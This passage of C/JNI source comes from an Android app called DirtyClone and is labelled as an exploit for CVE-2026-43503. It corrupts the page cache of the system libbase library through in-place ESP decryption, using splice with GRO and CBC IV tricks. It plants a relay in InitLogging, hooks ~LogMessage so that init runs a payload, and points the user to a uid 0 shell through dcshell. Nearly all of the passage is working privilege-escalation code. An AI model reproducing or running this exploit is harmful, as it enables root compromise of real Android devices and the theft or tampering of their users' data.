        log_append("ERROR: key material size %d != expected 64\n", (int)key_mat_len);
        goto dfi_done;
    }
    jbyte *key_bytes = (*env)->GetByteArrayElements(env, jKeyMaterial, NULL);
    if (!key_bytes) {
        log_append("ERROR: GetByteArrayElements failed for key material\n");
        goto dfi_done;
    }
    uint8_t aes_key[32], hmac_key[32];
    memcpy(aes_key, key_bytes, 32);
    memcpy(hmac_key, key_bytes + 32, 32);
    (*env)->ReleaseByteArrayElements(env, jKeyMaterial, key_bytes, 0);

    aes256_key_expand(aes_key);
    aes256_prepare_decrypt_keys();

    /* Read current file content at the target region */
    int target_fd_read = open(libbase_path, O_RDONLY);
    if (target_fd_read < 0) {
        log_append("ERROR: open(%s) for read: %s\n", libbase_path, strerror(errno));
        goto dfi_done;
    }

    int payload_file_offset = func_file_offset + bti_skip;  /* File offset where payload overwrites begin â€” skips BTI/PAC landing pad to preserve it */
    int original_read_size = ((payload_size + 15) / 16) * 16;  /* Round up payload_size to next 16-byte boundary â€” CBC operates on full 16-byte blocks, partial last block needs original bytes for padding */
    original = (uint8_t *)malloc(original_read_size);
    if (!original) {
        log_append("ERROR: malloc(%d) for original bytes failed\n", original_read_size);
        close(target_fd_read);
        goto dfi_done;
    }
    if (lseek(target_fd_read, payload_file_offset, SEEK_SET) < 0) {
        log_append("ERROR: lseek: %s\n", strerror(errno));
        close(target_fd_read);
        goto dfi_done;
    }
    ssize_t nread = read(target_fd_read, original, original_read_size);
    if (nread < original_read_size) {
        log_append("ERROR: read original: got %zd, need %d\n", nread, original_read_size);
        close(target_fd_read);
        goto dfi_done;
    }
    close(target_fd_read);

    log_append("Read %d bytes at offset 0x%x (func+%d, after BTI skip)\n",
               payload_size, payload_file_offset, bti_skip);

    struct timespec ts_total_start, ts_total_end;
    clock_gettime(CLOCK_MONOTONIC, &ts_total_start);

    int total_blocks = (payload_size + 15) / 16;
    log_append("CBC IV computation ready: %d blocks of 16 bytes (total %d bytes)\n",
               total_blocks, payload_size);

    /* Phase 1 block: first 16 bytes -> disable instruction (RETAA + NOPs) */
    uint8_t phase1_block[16];
    memcpy(phase1_block, &phase1_enc, 4);
    /* Fill remaining 12 bytes with NOP â€” pads the 16-byte CBC block so only word 0 (RETAA/RET/B) is active */
    uint32_t nop_enc = 0xD503201F;  /* ARM64 NOP (HINT #0) â€” harmless padding; execution never reaches these after RETAA/RET */
    for (int i = 1; i < 4; i++)
        memcpy(phase1_block + i * 4, &nop_enc, 4);

    /* Remember what we are about to overwrite so it can be restored later. */
    free(g_saved_orig);
    g_saved_orig = (uint8_t *)malloc(original_read_size);
    if (g_saved_orig) {
        memcpy(g_saved_orig, original, original_read_size);
        g_saved_orig_len = original_read_size;
        g_saved_payload_len = payload_size;
        g_saved_off = payload_file_offset;
        memcpy(g_saved_phase1, phase1_block, 16);
        snprintf(g_saved_path, sizeof(g_saved_path), "%s", libbase_path);
        log_append("Restore point saved: %d bytes at 0x%x\n", payload_size, payload_file_offset);
    }

    /* No pre-scan or skip optimization â€” every block is written unconditionally.
     * On re-frag, page cache already contains payload bytes, so old == desired
     * for most blocks. The CBC IV math handles this correctly (produces a
     * no-op write). Writing all blocks eliminates the dangerous partial-state
     * window that caused init crashes on re-frag. */
    log_append("Targets: %d blocks to write (all blocks, no skip optimization)\n",
               total_blocks);

    /* â”€â”€â”€ STEP D: Three-Phase Block Write (CBC 16-byte) â”€â”€â”€ */
    log_append("\n=== STEP D: Three-Phase Write (CBC 16-byte blocks) ===\n");

    int udp_sock = create_udp_socket(encapPort, senderPort);
    if (udp_sock < 0) {
        goto dfi_done;
    }

    int target_fd = open(libbase_path, O_RDONLY);
    if (target_fd < 0) {
        log_append("ERROR: open(%s) for splice: %s\n", libbase_path, strerror(errno));
        close(udp_sock);
        goto dfi_done;
    }

    uint32_t seq_num;
    {
        struct timespec ts;
        clock_gettime(CLOCK_MONOTONIC, &ts);
        seq_num = (uint32_t)(ts.tv_nsec ^ (ts.tv_sec << 16)) | 0x100;
    }
    writes_ok = 0;
    writes_fail = 0;

    /* â”€â”€ Phase 1: Disable function (write RETAA+NOPs as block 0) â”€â”€ */
    log_append("\n--- Phase 1: Disable at offset 0x%x (16-byte block) ---\n",
               payload_file_offset);
    flush_to_ui("[P1] Writing RETAA+NOPs block...\n");
    {
        uint8_t orig_block0[16];
        memcpy(orig_block0, original, 16);

        log_append("  Phase1 block: ");
        for (int i = 0; i < 16; i++) log_append("%02x ", phase1_block[i]);
        log_append("\n");

        seq_num++;
        int rc = do_cbc_block_splice(target_fd, payload_file_offset,
                     orig_block0, phase1_block, hmac_key, 32, icv_len,
                     (uint32_t)spiValue, seq_num, udp_sock);
        if (rc < 0) {
            log_append("  Phase 1 FAILED\n");
            flush_to_ui("[P1] FAILED!\n");
            writes_fail++;
        } else {
            /* rc is always 1 â€” do_cbc_block_splice no longer returns 0 (skip removed).
             * On re-frag where old == desired, the CBC IV produces a no-op write
             * which is safe and keeps the block sequence complete. */
            writes_ok++;
            log_append("  Phase 1 OK: RETAA+NOPs block written\n");
            flush_to_ui("[P1] OK â€” RETAA+NOPs written\n");
        }
    }

    usleep(10000);

    /* â”€â”€ Phase 2: Write payload body (blocks 1 through total_blocks-1) â”€â”€ */
    log_append("\n--- Phase 2: Payload body (blocks 1-%d) ---\n", total_blocks - 1);
    {
        int p2_ok = 0;
        int p2_fail = 0;
        int p2_total = total_blocks - 1;
        int p2_report_interval = p2_total / 10;
        if (p2_report_interval < 1) p2_report_interval = 1;

        for (int b = 1; b < total_blocks; b++) {
            int off = b * 16;
            int blen = 16;
            if (off + blen > payload_size) blen = payload_size - off;

            uint8_t blk_old[16], blk_desired[16];
            memcpy(blk_old, original + off, blen);
            memcpy(blk_desired, payload + off, blen);

            /* Pad partial last block with original file bytes */
            if (blen < 16) {
                memcpy(blk_old + blen, original + off + blen, 16 - blen);
                memcpy(blk_desired + blen, original + off + blen, 16 - blen);
            }

            /* No skip optimization â€” every block is written unconditionally.
             * When blk_old == blk_desired (re-frag case), the CBC IV math
             * produces a no-op write that leaves the page cache unchanged.
             * This eliminates the dangerous partial-state window between
             * Phase 1 and Phase 3 that crashed init on re-frag. */

            seq_num++;
            int rc = do_cbc_block_splice(target_fd, payload_file_offset + off,
                                         blk_old, blk_desired, hmac_key, 32, icv_len,
                                         (uint32_t)spiValue, seq_num, udp_sock);
            if (rc < 0) {
                p2_fail++;
                writes_fail++;
                log_append("  Write %d/%d FAILED (block %d at 0x%x)\n",
                           p2_ok + p2_fail, p2_total, b,
                           payload_file_offset + off);
            } else {
                p2_ok++;
                writes_ok++;

                /* Progress report every ~10% */
                if (p2_ok % p2_report_interval == 0 || p2_ok == 1) {
                    log_append("  Write %d/%d OK (block %d)\n",
                               p2_ok, p2_total, b);
                    log_append("Block progress: %d/%d\n", p2_ok, p2_total);
                }
            }
        }
        log_append("  Phase 2 complete: %d writes OK, %d failed\n",
                   p2_ok, p2_fail);
    }

    usleep(10000);

    /* â”€â”€ Phase 3: Activate payload (overwrite block 0 with actual entry) â”€â”€
     *
     * CRITICAL: After Phase 1, the page cache at block 0 contains
     * phase1_block (RETAA+NOPs), NOT the original file content.
     * Phase 3 must use phase1_block as old_content.
     */
    log_append("\n--- Phase 3: Activate payload entry (block 0) ---\n");
    flush_to_ui("[P3] Writing payload entry block...\n");
    {
        uint8_t entry_desired[16];
        memcpy(entry_desired, payload, 16);

        log_append("  old (Phase1): ");
        for (int i = 0; i < 16; i++) log_append("%02x ", phase1_block[i]);
        log_append("\n  new (entry):  ");
        for (int i = 0; i < 16; i++) log_append("%02x ", entry_desired[i]);
        log_append("\n");

        seq_num++;
        int rc = do_cbc_block_splice(target_fd, payload_file_offset,
                     phase1_block, entry_desired, hmac_key, 32, icv_len,
                     (uint32_t)spiValue, seq_num, udp_sock);
        if (rc < 0) {
            log_append("  Phase 3 FAILED\n");
            flush_to_ui("[P3] FAILED!\n");
            writes_fail++;
        } else {
            /* rc is always 1 â€” do_cbc_block_splice no longer returns 0 (skip removed).
             * Phase 3 writes the payload entry block over the Phase 1 RETAA+NOPs.
             * On re-frag, old_content (phase1_block) will differ from entry_desired
             * (payload[0..15]) so this is always a real write. */
            writes_ok++;
            log_append("  Phase 3 OK: ACTIVATED\n");
            flush_to_ui("[P3] OK â€” payload entry written\n");
        }
    }

    g_last_seq = seq_num;
    clock_gettime(CLOCK_MONOTONIC, &ts_total_end);
    total_write_time = (ts_total_end.tv_sec - ts_total_start.tv_sec) +
                              (ts_total_end.tv_nsec - ts_total_start.tv_nsec) / 1e9;

    log_append("\nWrite summary: %d OK, %d failed (%.1fs total)\n",
               writes_ok, writes_fail, total_write_time);

    /* â”€â”€â”€ STEP E: Verify via mmap â”€â”€â”€ */
    log_append("\n=== STEP E: Verification ===\n");
    usleep(50000);  /* let kernel flush */

    int vrc = verify_write(libbase_path, payload_file_offset, payload, payload_size);
    if (vrc == 0) {
        log_append("\n*** PAGE CACHE MODIFIED â€” PAYLOAD DEPLOYED ***\n");

        /* Pin the payload page and drive init's reaper/log path while it is
         * still resident.  Without the pin the page can be evicted before
         * init ever executes the hook. */
        long page_size = sysconf(_SC_PAGESIZE);
        off_t page_start = payload_file_offset & ~(off_t)(page_size - 1);
        size_t pin_len = (size_t)((payload_file_offset + payload_size +
                                   page_size - 1) & ~(off_t)(page_size - 1)) -
                         (size_t)page_start;
        void *pin = mmap(NULL, pin_len, PROT_READ, MAP_SHARED, target_fd,
                         page_start);
        if (pin != MAP_FAILED && mlock(pin, pin_len) == 0) {
            g_pin_map = pin;
            g_pin_len = pin_len;
            g_pin_fd = target_fd;
            log_append("Page pinned (%zu bytes) â€” triggering init reaper\n",
                       pin_len);
        } else {
            if (pin != MAP_FAILED) munmap(pin, pin_len);
            g_pin_fd = target_fd;
            log_append("Page pin failed (%s) â€” keeping fd open\n",
                       strerror(errno));
        }
        /* One adopted orphan is enough.  The readiness barrier below waits
         * for the child exec, so repeated init reaps only add extra chances
         * to enter the transient hook while the page is being restored. */
        trigger_init_reap();
        usleep(250000);

        int still = verify_write(libbase_path, payload_file_offset,
                                 payload, payload_size);
        if (still == 0) {
            log_append("*** PAYLOAD LIVE â€” init executes it on its next log call ***\n");
            log_append("*** The app cannot connect to an init socket (SELinux); ***\n");
            log_append("*** run client/dcshell from adb for the uid 0 shell. ***\n");
            flush_to_ui("[WH]\nPayload deployed. Connect with dcshell from adb.\n");
        } else {
            log_append("*** Payload page was reclaimed before init ran it ***\n");
            flush_to_ui("[ERR] Payload page reclaimed â€” retry or reboot.\n");
        }
    } else {
        log_append("\n*** VERIFICATION: some bytes differ (see above) ***\n");
        log_append("*** Forward frag incomplete ***\n");
    }

    if (g_pin_fd >= 0)
        g_pin_fd = target_fd;  /* owned by pin state, released by nativeRelease */
    else
        close(target_fd);
    close(udp_sock);

dfi_done:
    log_append("\n=== DirtyClone COMPLETE ===\n");
    log_append("Total relay writes: %d OK / %d fail (%.1fs)\n",
               writes_ok, writes_fail, total_write_time);

    free(original);
    free(payload);
    g_payload_bytes = NULL;
    g_payload_byte_count = 0;
    g_env = NULL;
    g_callback = NULL;
    g_appendLog_mid = NULL;

    if (g_crash_log_fp) {
        fclose(g_crash_log_fp);
        g_crash_log_fp = NULL;
    }

    return (*env)->NewStringUTF(env, g_log);
}

/* Drop the page pin and close the retained fd.  Safe to call repeatedly. */
JNIEXPORT void JNICALL
Java_com_dirty_clone_Native_nativeReleasePin(
    JNIEnv *env, jclass clazz)
{
    (void)env; (void)clazz;
    release_pin();
}

/*
 * Restore the target function's original bytes.
 *
 * The XFRM SA must still be alive, so Java keeps the IpSecTransform open until
 * the caller asks for cleanup (or the app process dies / the device reboots,
 * both of which drop the corrupted page anyway).
 *
 * Order matters: first replace the entry block with the safe "return" stub so
 * init cannot execute half-restored body bytes, then restore the body, then
 * write the real entry block last.
 */
JNIEXPORT jstring JNICALL
Java_com_dirty_clone_Native_nativeRestore(
    JNIEnv *env, jclass clazz, jint encapPort, jint spiValue,
    jbyteArray jKeyMaterial, jint hmacTruncBytes, jint senderPort)
{
    (void)clazz;
    char out[512];
    out[0] = '\0';

    if (!g_saved_orig || g_saved_off < 0 || g_saved_orig_len <= 0) {
        snprintf(out, sizeof(out), "restore: no saved state");
        return (*env)->NewStringUTF(env, out);
    }
    if ((*env)->GetArrayLength(env, jKeyMaterial) != 64) {
        snprintf(out, sizeof(out), "restore: bad key material");
        return (*env)->NewStringUTF(env, out);
    }

    jbyte *kb = (*env)->GetByteArrayElements(env, jKeyMaterial, NULL);
    if (!kb) {
        snprintf(out, sizeof(out), "restore: key access failed");
        return (*env)->NewStringUTF(env, out);
    }
    uint8_t aes_key[32], hmac_key[32];
    memcpy(aes_key, kb, 32);
    memcpy(hmac_key, kb + 32, 32);
    (*env)->ReleaseByteArrayElements(env, jKeyMaterial, kb, JNI_ABORT);

    aes256_key_expand(aes_key);
    aes256_prepare_decrypt_keys();

    int fd = open(g_saved_path, O_RDONLY);
    if (fd < 0) {
        snprintf(out, sizeof(out), "restore: open failed: %s", strerror(errno));
        return (*env)->NewStringUTF(env, out);
    }
    int udp = create_udp_socket(encapPort, senderPort);
    if (udp < 0) {
        close(fd);
        snprintf(out, sizeof(out), "restore: udp socket failed");
        return (*env)->NewStringUTF(env, out);
    }

    /* Continue the ESP sequence; the SA has a 32-packet replay window, so a
     * fresh low sequence would be dropped as a replay. */
    uint32_t seq = g_last_seq;
    int ok = 0, fail = 0;
    int icv = (int)hmacTruncBytes;
    int blocks = g_saved_orig_len / 16;
    uint8_t cur[16];

    /* 1. safe stub in the entry block */
    if (pread(fd, cur, 16, g_saved_off) == 16) {
        seq++;
        if (do_cbc_block_splice(fd, g_saved_off, cur, g_saved_phase1,
                                hmac_key, 32, icv, (uint32_t)spiValue, seq, udp) >= 0)
            ok++; else fail++;
    } else fail++;

    /* 2. body blocks */
    for (int b = 1; b < blocks; b++) {
        int off = g_saved_off + b * 16;
        if (pread(fd, cur, 16, off) != 16) { fail++; continue; }
        seq++;
        if (do_cbc_block_splice(fd, off, cur, g_saved_orig + b * 16,
                                hmac_key, 32, icv, (uint32_t)spiValue, seq, udp) >= 0)
            ok++; else fail++;
    }

    /* 3. real entry block last */
    seq++;
    if (do_cbc_block_splice(fd, g_saved_off, g_saved_phase1, g_saved_orig,
                            hmac_key, 32, icv, (uint32_t)spiValue, seq, udp) >= 0)
        ok++; else fail++;

    usleep(50000);
    int vrc = verify_write(g_saved_path, g_saved_off, g_saved_orig,
                           g_saved_payload_len);
    close(udp);
    close(fd);

    snprintf(out, sizeof(out), "restore: %d ok, %d failed, verify=%s",
             ok, fail, vrc == 0 ? "clean" : "MISMATCH");
    if (vrc == 0) {
        free(g_saved_orig);
        g_saved_orig = NULL;
        release_pin();
    }
    return (*env)->NewStringUTF(env, out);
}

/*
 * CVE-2026-43503 feasibility probe: one ESP-in-UDP packet whose ciphertext is
 * a page-cache page, sent to a local UdpEncapsulationSocket in the hope that
 * GRO coalesces it and drops SKBFL_SHARED_FRAG before ESP decrypts in place.
 * Returns the byte before/after so the caller can see whether the write landed.
 */
JNIEXPORT jstring JNICALL
Java_com_dirty_clone_Native_nativeGroProbe(
    JNIEnv *env, jclass clazz, jint encapPort, jint spiValue,
    jstring path, jint off, jint desired, jint seqIn)
{
    (void)clazz;
    char out[384];
    const char *p = (*env)->GetStringUTFChars(env, path, NULL);
    if (!p) return (*env)->NewStringUTF(env, "gro: path error");

    int fd = open(p, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        snprintf(out, sizeof(out), "gro: open %s: %s", p, strerror(errno));
        (*env)->ReleaseStringUTFChars(env, path, p);
        return (*env)->NewStringUTF(env, out);
    }
    unsigned char cur = 0;
    if (pread(fd, &cur, 1, off) != 1) {
        snprintf(out, sizeof(out), "gro: read: %s", strerror(errno));
        close(fd);
        (*env)->ReleaseStringUTFChars(env, path, p);
        return (*env)->NewStringUTF(env, out);
    }

    unsigned char ks = (unsigned char)(cur ^ (unsigned char)desired);
    uint16_t nonce = GRO_IV_TAB[ks];

    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) {
        snprintf(out, sizeof(out), "gro: socket: %s", strerror(errno));
        close(fd);
        (*env)->ReleaseStringUTFChars(env, path, p);
        return (*env)->NewStringUTF(env, out);
    }
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port = htons((uint16_t)encapPort);
    dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(sock, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        snprintf(out, sizeof(out), "gro: connect: %s", strerror(errno));
        close(sock); close(fd);
        (*env)->ReleaseStringUTFChars(env, path, p);
        return (*env)->NewStringUTF(env, out);
    }

    uint32_t spi = htonl((uint32_t)spiValue);
    uint32_t sq = htonl((uint32_t)seqIn);
    uint8_t hdr[16];
    memset(hdr, 0, sizeof(hdr));
    memcpy(hdr, &spi, 4);
    memcpy(hdr + 4, &sq, 4);
    hdr[14] = (uint8_t)(nonce >> 8);
    hdr[15] = (uint8_t)(nonce & 0xff);

    ssize_t s1 = send(sock, hdr, sizeof(hdr), MSG_MORE);

    int pp[2];
    if (pipe(pp) < 0) {
        snprintf(out, sizeof(out), "gro: pipe: %s", strerror(errno));
        close(sock); close(fd);
        (*env)->ReleaseStringUTFChars(env, path, p);
        return (*env)->NewStringUTF(env, out);
    }
    size_t len = 4096 - ((size_t)off & 4095);
    loff_t o = (loff_t)off;
    ssize_t s2 = splice(fd, &o, pp[1], NULL, len, SPLICE_F_MOVE);
    ssize_t s3 = splice(pp[0], NULL, sock, NULL, len, SPLICE_F_MOVE | SPLICE_F_MORE);
    uint8_t trail[18];
    memset(trail, 0, sizeof(trail));
    trail[1] = 17;
    ssize_t s4 = send(sock, trail, sizeof(trail), 0);

    usleep(150000);

    unsigned char after = 0;
    (void)pread(fd, &after, 1, off);
    snprintf(out, sizeof(out),
             "gro: cur=%02x want=%02x nonce=%04x hdr=%zd page=%zd/%zd tag=%zd after=%02x",
             cur, (unsigned char)desired, nonce, s1, s2, s3, s4, after);

    close(pp[0]); close(pp[1]);
    close(sock);
    close(fd);
    (*env)->ReleaseStringUTFChars(env, path, p);
    return (*env)->NewStringUTF(env, out);
}

/* â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•
 * CVE-2026-43503 (DirtyClone) relay activation.
 *
 * The GRO writer writes one byte per packet and scrambles the 15 bytes that
 * follow the target.  So the relay body is written into a cold function
 * (InitLogging, called once at boot) with ascending writes, and then the hot
 * ~LogMessage entry is replaced by a 4-byte branch to it.  The branch write
 * only dirties the 15 bytes after the entry, which are dead by then.
 * â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â• */

static uint32_t g_gro_spi;
static int g_gro_delay_us = 2000;

/* Restore point: original bytes of the whole page tail we touch. */
static uint8_t *g_gro_saved = NULL;
static int g_gro_saved_len = 0;
static off_t g_gro_saved_off = -1;
static char g_gro_saved_path[256];
static uint8_t *g_gro_hook_saved = NULL;
static int g_gro_hook_saved_len = 0;
static off_t g_gro_hook_saved_off = -1;
static int find_elf_symbol_offset(int fd, const char *wanted,
                                  off_t *file_offset, size_t *func_size,
                                  uint64_t *symbol_vaddr) {
    Elf64_Ehdr eh;
    if (pread(fd, &eh, sizeof(eh), 0) != (ssize_t)sizeof(eh)) return -EIO;
    if (memcmp(eh.e_ident, ELFMAG, SELFMAG) != 0 ||
        eh.e_ident[EI_CLASS] != ELFCLASS64) return -ENOEXEC;

    Elf64_Phdr *ph = calloc(eh.e_phnum, sizeof(*ph));
    Elf64_Shdr *sh = calloc(eh.e_shnum, sizeof(*sh));
    if (!ph || !sh) { free(ph); free(sh); return -ENOMEM; }
    for (uint16_t i = 0; i < eh.e_phnum; i++) {
        if (pread(fd, &ph[i], sizeof(ph[i]),
                  (off_t)eh.e_phoff + (off_t)i * eh.e_phentsize) !=
            (ssize_t)sizeof(ph[i])) { free(ph); free(sh); return -EIO; }
    }
    for (uint16_t i = 0; i < eh.e_shnum; i++) {
        if (pread(fd, &sh[i], sizeof(sh[i]),
                  (off_t)eh.e_shoff + (off_t)i * eh.e_shentsize) !=
            (ssize_t)sizeof(sh[i])) { free(ph); free(sh); return -EIO; }
    }

    int result = -ENOENT;
    for (uint16_t i = 0; i < eh.e_shnum && result < 0; i++) {
        if (sh[i].sh_type != SHT_DYNSYM || sh[i].sh_entsize < sizeof(Elf64_Sym) ||
            sh[i].sh_link >= eh.e_shnum) continue;
        size_t strsz = (size_t)sh[sh[i].sh_link].sh_size;
        char *strtab = malloc(strsz ? strsz : 1);
        if (!strtab) { result = -ENOMEM; break; }
        if (pread(fd, strtab, strsz, (off_t)sh[sh[i].sh_link].sh_offset) !=
            (ssize_t)strsz) { free(strtab); result = -EIO; break; }
        size_t count = (size_t)(sh[i].sh_size / sh[i].sh_entsize);
        for (size_t j = 0; j < count; j++) {
            Elf64_Sym sym;
            if (pread(fd, &sym, sizeof(sym),
                      (off_t)sh[i].sh_offset + (off_t)j * sh[i].sh_entsize) !=
                (ssize_t)sizeof(sym)) { result = -EIO; break; }
            if (sym.st_name >= strsz || strcmp(strtab + sym.st_name, wanted) != 0)
                continue;
            for (uint16_t k = 0; k < eh.e_phnum; k++) {
                if (ph[k].p_type != PT_LOAD ||
                    sym.st_value < ph[k].p_vaddr ||
                    sym.st_value >= ph[k].p_vaddr + ph[k].p_filesz) continue;
                *file_offset = (off_t)(ph[k].p_offset + (sym.st_value - ph[k].p_vaddr));
                *func_size = (size_t)sym.st_size;
                if (symbol_vaddr) *symbol_vaddr = sym.st_value;
                result = 0;
                break;
            }
            break;
        }
        free(strtab);
    }
    free(ph);
    free(sh);
    return result;
}

static int skip_aarch64_landing_pad(int fd, off_t *file_offset,
                                    size_t *func_size, uint64_t *symbol_vaddr) {
    for (int i = 0; i < 2; i++) {
        uint32_t insn = 0;
        if (pread(fd, &insn, sizeof(insn), *file_offset) != (ssize_t)sizeof(insn))
            return -EIO;
        switch (insn) {
        case 0xd503233fU: case 0xd503237fU: case 0xd503241fU:
        case 0xd503245fU: case 0xd503249fU: case 0xd50324dfU:
            *file_offset += 4;
            *symbol_vaddr += 4;
            if (*func_size >= 4) *func_size -= 4;
            continue;
        default:
            return 0;
        }
    }
    return 0;
}

/* One GRO/ESP 1-byte write.  Returns 0 on dispatch, negative errno on setup. */
static int gro_write_byte(int fd, int sock, int off, unsigned char desired,
                          uint32_t seq) {
    unsigned char cur = 0;
    if (pread(fd, &cur, 1, off) != 1) return -errno;
    unsigned char ks = (unsigned char)(cur ^ desired);
    uint16_t nonce = GRO_IV_TAB[ks];

    uint32_t spi = htonl((uint32_t)g_gro_spi);
    uint32_t sq = htonl(seq);
    uint8_t hdr[16];
    memset(hdr, 0, sizeof(hdr));
    memcpy(hdr, &spi, 4);
    memcpy(hdr + 4, &sq, 4);
    hdr[14] = (uint8_t)(nonce >> 8);
    hdr[15] = (uint8_t)(nonce & 0xff);

    if (send(sock, hdr, sizeof(hdr), MSG_MORE) != (ssize_t)sizeof(hdr))
        return -errno;

    int pp[2];
    if (pipe(pp) < 0) return -errno;
    size_t len = 4096 - ((size_t)off & 4095);
    loff_t o = (loff_t)off;
    ssize_t n1 = splice(fd, &o, pp[1], NULL, len, SPLICE_F_MOVE);
    ssize_t n2 = splice(pp[0], NULL, sock, NULL, len, SPLICE_F_MOVE | SPLICE_F_MORE);
    uint8_t trail[18];
    memset(trail, 0, sizeof(trail));
    trail[1] = 17;
    ssize_t n3 = send(sock, trail, sizeof(trail), 0);
    close(pp[0]);
    close(pp[1]);
    if (n1 < 0 || n2 < 0 || n3 != (ssize_t)sizeof(trail)) return -EIO;
    return 0;
}

JNIEXPORT jstring JNICALL
Java_com_dirty_clone_Native_nativeGroRelay(
    JNIEnv *env, jclass clazz, jint encapPort, jint spiValue,
    jbyteArray jCore, jint seqStart)
{
    (void)clazz;
    log_clear();

    /* Refuse a second write if the shell listener from this boot is still
     * alive.  This catches app restarts/reinstalls that bypass the Java boot
     * guard and is especially important on devices where the first run can
     * leave the init-side guard open after the Activity process is recreated. */
    if (probe_relay(0) || wait_for_shell_listener(0) == 0) {
        log_append("DirtyClone listener already active; reboot before rerun\n");
        return (*env)->NewStringUTF(env, g_log);
    }
    g_gro_spi = (uint32_t)spiValue;
    uint32_t seq = (uint32_t)seqStart;

    jsize core_len = (*env)->GetArrayLength(env, jCore);
    if (core_len < 64 || (core_len % 4) != 0) {
        log_append("gro: bad core size %d\n", (int)core_len);
        return (*env)->NewStringUTF(env, g_log);
    }
    int core_size = (int)core_len;
    uint8_t *core = malloc(core_size);
    if (!core) return (*env)->NewStringUTF(env, "gro: oom");
    (*env)->GetByteArrayRegion(env, jCore, 0, core_size, (jbyte *)core);

    const char *libbase = resolve_libbase_path();
    log_append("gro: target %s\n", libbase);
    elf_result_t elf;
    if (parse_elf_find_logmessage(libbase, &elf, 8, core_size) < 0) {
        log_append("gro: ELF parse failed\n");
        free(core);
        return (*env)->NewStringUTF(env, g_log);
    }
    /* Re-frag guard: a 4-byte B at ~LogMessage means the relay is already
     * installed.  Writing again would scramble live code. */
    {
        int ifd = open(libbase, O_RDONLY | O_CLOEXEC);
        uint32_t first = 0;
        int n = ifd >= 0 ? (int)pread(ifd, &first, 4, (off_t)elf.func_offset) : 0;
        if (ifd >= 0) close(ifd);
        if (n == 4 && (first & 0xFC000000u) == 0x14000000u) {
            log_append("gro: already patched (B 0x%08x at ~LogMessage) â€” restore or reboot\n", first);
            free(core);
            return (*env)->NewStringUTF(env, g_log);
        }
    }

    int pro_count = elf.prologue_count;
    int final_size = pro_count * 8 + core_size + 4;
    uint8_t *payload = calloc(1, final_size);
    if (!payload) { free(core); return (*env)->NewStringUTF(env, "gro: oom"); }
    memcpy(payload, elf.prologue, pro_count * 4);
    memcpy(payload + pro_count * 4, core, core_size);
    for (int i = 0; i < pro_count; i++) {
        uint32_t insn, inv;
        memcpy(&insn, elf.prologue + (pro_count - 1 - i) * 4, 4);
        inv = invert_prologue_insn(insn);
        memcpy(payload + pro_count * 4 + core_size + i * 4, &inv, 4);
    }
    {
        uint32_t ret = ARM64_RET;
        if (elf.word0 == 0xD503233F && cpu_has_pac()) ret = 0xD65F0BFF;
        else if (elf.word0 == 0xD503237F && cpu_has_pac()) ret = 0xD65F0FFF;
        memcpy(payload + final_size - 4, &ret, 4);
    }

    int fd = open(libbase, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        log_append("gro: open libbase: %s\n", strerror(errno));
        free(payload); free(core);
        return (*env)->NewStringUTF(env, g_log);
    }

    off_t cave_off = 0;
    size_t cave_size = 0;
    uint64_t cave_va = 0;
    int need_isolated_cave = 0;
    int rc = find_elf_symbol_offset(fd,
            "_ZN7android4base11InitLoggingEPPcONSt3__18functionIFvNS0_5LogIdENS0_11LogSeverityEPKcS8_jS8_EEEONS4_IFvS8_EEE",
            &cave_off, &cave_size, &cave_va);
    if (rc == 0) {
        /* The page-cache writer operates on one page tail at a time, and the
         * restore point is likewise a single tail.  Some vendor libbase
         * builds place InitLogging a few bytes before a page boundary.  Do
         * not let the relay body straddle that boundary: move the cave to the
         * next page while staying inside the same cold function. */
        long ps = sysconf(_SC_PAGESIZE);
        if (ps > 0) {
            off_t page = cave_off & ~(off_t)(ps - 1);
            size_t page_tail = (size_t)(ps - (cave_off - page));
            if (page_tail < (size_t)final_size) {
                off_t next = page + ps;
                off_t delta = next - cave_off;
                if (delta <= 0 || (uint64_t)delta >= cave_size ||
                    cave_size - (size_t)delta < (size_t)final_size) {
                    log_append("gro: InitLogging cave crosses page boundary "
                               "(%zu bytes at 0x%lx), no safe in-function cave\n",
                               page_tail, (long)cave_off);
                    rc = -ENOSPC;
                    need_isolated_cave = 1;
                } else {
                    cave_off = next;
                    cave_va += (uint64_t)delta;
                    cave_size -= (size_t)delta;
                    log_append("gro: cave advanced to page boundary "
                               "off=0x%lx va=0x%llx size=%zu\n",
                               (long)cave_off, (unsigned long long)cave_va,
                               cave_size);
                }
            }
        }
    }
    if (rc == 0) rc = skip_aarch64_landing_pad(fd, &cave_off, &cave_size, &cave_va);
    if (rc != 0 && !need_isolated_cave) {
        log_append("gro: cave symbol not found %d\n", rc);
        close(fd); free(payload); free(core);
        return (*env)->NewStringUTF(env, g_log);
    }
    if (!need_isolated_cave && (size_t)final_size > cave_size) {
        log_append("gro: cave too small (%d > %zu)\n", final_size, cave_size);
        close(fd); free(payload); free(core);
        return (*env)->NewStringUTF(env, g_log);
    }

    off_t hook_off = (off_t)elf.func_offset;
    uint64_t hook_va = elf.func_offset;
    {
        size_t s = elf.func_size;
        off_t o = hook_off;
        uint64_t v = hook_va;
        if (skip_aarch64_landing_pad(fd, &o, &s, &v) == 0) {
            hook_off = o; hook_va = v;
        }
    }

    /* Keep the payload cave off the hook page when the normal InitLogging
     * cavity lands there.  The byte-granular GRO entry write may disturb the
     * rest of its page; isolating the cave prevents that disturbance from
     * destroying the relay body itself. */
    long cave_ps = sysconf(_SC_PAGESIZE);
    off_t hook_page = cave_ps > 0 ? (hook_off & ~(off_t)(cave_ps - 1)) : -1;
    off_t cave_page = cave_ps > 0 ? (cave_off & ~(off_t)(cave_ps - 1)) : -2;
